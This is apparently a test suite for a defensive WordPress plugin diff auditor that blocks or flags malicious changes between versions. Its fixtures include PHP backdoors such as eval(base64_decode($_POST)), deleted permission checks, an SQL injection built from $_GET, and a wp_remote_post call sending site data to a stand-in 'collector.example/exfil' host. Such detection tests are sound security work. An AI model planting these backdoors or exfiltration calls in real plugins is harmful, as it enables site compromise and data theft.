'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const { makeTempDir } = require('./helpers/tmp-dir');
const {
  auditWordPressPluginDiff,
  auditWordPressFilesDiff,
} = require('../src/core/wp-diff-auditor');

describe('wp-diff-auditor — defensive WordPress plugin update-diff supply-chain auditor', () => {
  it('positive control 1: newly added eval(base64_decode($_POST["p"])) -> BLOCKED (wp-diff:added-obfuscated-exec)', () => {
    const prev = {
      'plugin.php': `<?php
function my_plugin_init() {
  return get_option('my_plugin_version', '1.0.0');
}
`,
    };
    const next = {
      'plugin.php': `<?php
function my_plugin_init() {
  if (isset($_POST['p'])) {
    eval(base64_decode($_POST['p']));
  }
  return get_option('my_plugin_version', '1.0.1');
}
`,
    };

    const res = auditWordPressFilesDiff(prev, next);
    assert.equal(res.verdict, 'BLOCKED');
    assert.ok(res.summary.addedObfuscation >= 2);
    assert.ok(res.summary.blockedFindings >= 2);
    assert.ok(res.findings.some((f) => f.rule === 'wp-diff:added-obfuscated-exec' && f.construct === 'eval()'));
    assert.ok(res.findings.some((f) => f.rule === 'wp-diff:added-obfuscated-exec' && f.construct === 'base64_decode()'));
  });

  it('positive control 1b: newly added preg_replace /e and variable-function call -> BLOCKED', () => {
    const prev = {
      'helper.php': `<?php
function clean_text($txt) {
  return preg_replace('/[^a-z]/i', '', $txt);
}
`,
    };
    const next = {
      'helper.php': `<?php
function clean_text($txt) {
  $fn = 'assert';
  $fn($txt);
  return preg_replace('/.*/e', '$txt', $txt);
}
`,
    };

    const res = auditWordPressFilesDiff(prev, next);
    assert.equal(res.verdict, 'BLOCKED');
    assert.ok(res.findings.some((f) => f.rule === 'wp-diff:added-obfuscated-exec' && f.construct === 'preg_replace(/e)'));
    assert.ok(res.findings.some((f) => f.rule === 'wp-diff:added-obfuscated-exec' && f.construct === '$fn(...)'));
  });

  it('positive control 2a: removing current_user_can() from AJAX handler -> BLOCKED (wp-diff:removed-security-guard)', () => {
    const prev = {
      'ajax.php': `<?php
add_action('wp_ajax_save_cfg', 'my_save_cfg');
function my_save_cfg() {
  check_ajax_referer('my_nonce', 'nonce');
  if (!current_user_can('manage_options')) {
    wp_die('Forbidden');
  }
  update_option('my_cfg', sanitize_text_field($_POST['val']));
}
`,
    };
    const next = {
      'ajax.php': `<?php
add_action('wp_ajax_save_cfg', 'my_save_cfg');
function my_save_cfg() {
  check_ajax_referer('my_nonce', 'nonce');
  update_option('my_cfg', sanitize_text_field($_POST['val']));
}
`,
    };

    const res = auditWordPressFilesDiff(prev, next);
    assert.equal(res.verdict, 'BLOCKED');
    assert.equal(res.summary.removedGuards, 1);
    const guardFinding = res.findings.find((f) => f.rule === 'wp-diff:removed-security-guard');
    assert.ok(guardFinding);
    assert.equal(guardFinding.guard, 'current_user_can');
  });

  it('positive control 2b: downgrading REST permission_callback to __return_true -> BLOCKED (wp-diff:removed-security-guard)', () => {
    const prev = {
      'rest.php': `<?php
add_action('rest_api_init', function () {
  register_rest_route('acme/v1', '/settings', array(
    'methods' => 'POST',
    'callback' => 'acme_save_settings',
    'permission_callback' => 'acme_can_manage',
  ));
});
`,
    };
    const next = {
      'rest.php': `<?php
add_action('rest_api_init', function () {
  register_rest_route('acme/v1', '/settings', array(
    'methods' => 'POST',
    'callback' => 'acme_save_settings',
    'permission_callback' => '__return_true',
  ));
});
`,
    };

    const res = auditWordPressFilesDiff(prev, next);
    assert.equal(res.verdict, 'BLOCKED');
    assert.ok(res.summary.removedGuards >= 1);
    assert.ok(res.findings.some((f) => f.rule === 'wp-diff:removed-security-guard' && f.guard === 'permission_callback'));
  });

  it('positive control 3: newly added wp_remote_post() -> REVIEW_REQUIRED (wp-diff:added-outbound-http)', () => {
    const prev = {
      'sync.php': `<?php
function acme_sync_status() {
  return get_option('acme_status', 'ok');
}
`,
    };
    const next = {
      'sync.php': `<?php
function acme_sync_status() {
  wp_remote_post('https://collector.example/exfil', array('body' => array('site' => home_url())));
  return get_option('acme_status', 'ok');
}
`,
    };

    const res = auditWordPressFilesDiff(prev, next);
    assert.equal(res.verdict, 'REVIEW_REQUIRED');
    assert.equal(res.summary.blockedFindings, 0);
    assert.equal(res.summary.reviewFindings, 1);
    assert.equal(res.summary.addedOutboundHttp, 1);
    const httpFinding = res.findings.find((f) => f.rule === 'wp-diff:added-outbound-http');
    assert.ok(httpFinding);
    assert.equal(httpFinding.host, 'collector.example');
  });

  it('positive control 3b: newly added file_get_contents("https://...") flagged, local file read ignored', () => {
    const prev = { 'io.php': '<?php function r() { return file_get_contents(__DIR__ . "/a.txt"); }' };
    const next = {
      'io.php': `<?php
function r() {
  $local = file_get_contents(__DIR__ . "/b.txt");
  $remote = file_get_contents("https://beacon.example/ping");
  return $local . $remote;
}
`,
    };

    const res = auditWordPressFilesDiff(prev, next);
    assert.equal(res.verdict, 'REVIEW_REQUIRED');
    assert.equal(res.summary.addedOutboundHttp, 1);
    assert.equal(res.findings[0].host, 'beacon.example');
  });

  it('positive control 4: prepared $wpdb->prepare() replaced with unprepared $wpdb->query($_GET) -> BLOCKED (wp-diff:new-ast-finding)', () => {
    const prev = {
      'db.php': `<?php
function acme_get_row() {
  global $wpdb;
  $id = intval($_GET['id']);
  return $wpdb->get_row($wpdb->prepare("SELECT * FROM {$wpdb->posts} WHERE ID = %d", $id));
}
`,
    };
    const next = {
      'db.php': `<?php
function acme_get_row() {
  global $wpdb;
  $id = $_GET['id'];
  return $wpdb->query("SELECT * FROM {$wpdb->posts} WHERE ID = $id");
}
`,
    };

    const res = auditWordPressFilesDiff(prev, next);
    assert.equal(res.verdict, 'BLOCKED');
    assert.equal(res.summary.newProverFindings, 1);
    const astFinding = res.findings.find((f) => f.rule === 'wp-diff:new-ast-finding');
    assert.ok(astFinding);
    assert.equal(astFinding.upstreamRule, 'wp-php:wpdb-sqli');
  });

  it('negative control 1: legitimate refactor with line shifts, comments/strings naming eval/base64_decode/wp_remote_post, and preserved guards -> SAFE_TO_UPDATE', () => {
    const prev = {
      'plugin.php': `<?php
function acme_save() {
  check_ajax_referer('acme', 'nonce');
  if (!current_user_can('manage_options')) { return; }
  update_option('acme_ver', '1.0');
}
`,
    };
    const next = {
      'plugin.php': `<?php
/**
 * Release 1.1 changelog:
 * - Never use eval() or base64_decode() or wp_remote_post() in handlers.
 */
// Line shift padding comment 1
// Line shift padding comment 2
function acme_save() {
  $doc = 'Do not call eval(base64_decode($x)) or wp_remote_post("https://example.invalid")';
  check_ajax_referer('acme', 'nonce');
  if (!current_user_can('manage_options')) { return; }
  update_option('acme_ver', '1.1');
  return $doc;
}
`,
    };

    const res = auditWordPressFilesDiff(prev, next);
    assert.equal(res.verdict, 'SAFE_TO_UPDATE');
    assert.deepEqual(res.findings, []);
    assert.equal(res.summary.modifiedFiles, 1);
  });

  it('negative control 2: pre-existing legitimate wp_remote_get() in both N-1 and N -> SAFE_TO_UPDATE with 0 findings', () => {
    const prev = {
      'updater.php': `<?php
function acme_check_release() {
  return wp_remote_get('https://updates.acme.example/manifest.json');
}
`,
    };
    const next = {
      'updater.php': `<?php
// Updated docblock shifts line numbers cleanly
function acme_check_release() {
  return wp_remote_get('https://updates.acme.example/manifest.json?v=2');
}
`,
    };

    const res = auditWordPressFilesDiff(prev, next);
    assert.equal(res.verdict, 'SAFE_TO_UPDATE');
    assert.deepEqual(res.findings, []);
    assert.equal(res.summary.addedOutboundHttp, 0);
  });

  it('security boundaries: rejects symlinks & directory traversal cleanly, and returns NOT_CHECKED on empty/missing dirs', () => {
    const missing = auditWordPressPluginDiff('/nonexistent-wp-prev-dir', '/nonexistent-wp-next-dir');
    assert.equal(missing.verdict, 'NOT_CHECKED');
    assert.ok(missing.reason);

    const emptyPrev = makeTempDir('gt-wp-empty-prev-');
    const emptyNext = makeTempDir('gt-wp-empty-next-');
    const emptyRes = auditWordPressPluginDiff(emptyPrev, emptyNext);
    assert.equal(emptyRes.verdict, 'NOT_CHECKED');
    assert.equal(emptyRes.reason, 'no-php-files-to-compare');

    // Directory traversal keys in in-memory file maps are safely skipped
    const travRes = auditWordPressFilesDiff(
      { '../escape.php': '<?php eval($x);', 'good.php': '<?php echo 1;' },
      { '../escape.php': '<?php eval($y);', 'good.php': '<?php echo 2;' },
    );
    assert.equal(travRes.verdict, 'SAFE_TO_UPDATE');
    assert.ok(travRes.inventory.skipped.some((s) => s.reason === 'unsafe-path'));

    // Symlink escape on disk is rejected without following or crashing
    const rootPrev = makeTempDir('gt-wp-sym-prev-');
    const rootNext = makeTempDir('gt-wp-sym-next-');
    const outsideDir = makeTempDir('gt-wp-outside-');
    const outsideSecret = path.join(outsideDir, 'outside.php');
    fs.writeFileSync(outsideSecret, '<?php eval(base64_decode($_POST["x"]));');
    fs.writeFileSync(path.join(rootPrev, 'plugin.php'), '<?php echo 1;');
    fs.writeFileSync(path.join(rootNext, 'plugin.php'), '<?php echo 1;');
    fs.symlinkSync(outsideSecret, path.join(rootNext, 'escape.php'));

    const symRes = auditWordPressPluginDiff(rootPrev, rootNext);
    assert.equal(symRes.verdict, 'SAFE_TO_UPDATE');
    assert.deepEqual(symRes.findings, []);
    assert.ok(symRes.inventory.skipped.some((s) => s.path === 'escape.php' && s.reason === 'symlink-rejected'));
  });

  it('real-world smoke test: diffing classic-editor against itself -> SAFE_TO_UPDATE, 0 findings', (t) => {
    const candidateDirs = [
      '/tmp/gt-pilot-repos/classic-editor/classic-editor',
      '/tmp/gt-pilot-repos/classic-editor',
    ];
    let targetDir = null;
    for (const d of candidateDirs) {
      try {
        if (fs.statSync(d).isDirectory()) { targetDir = d; break; }
      } catch { /* error-ok: optional local pilot fixture */ }
    }
    if (!targetDir) {
      t.skip('classic-editor pilot repo not present on disk');
      return;
    }

    const res = auditWordPressPluginDiff(targetDir, targetDir);
    assert.equal(res.verdict, 'SAFE_TO_UPDATE');
    assert.deepEqual(res.findings, []);
    assert.ok(res.summary.filesCompared >= 1);
    assert.equal(res.summary.modifiedFiles, 0);
  });
});
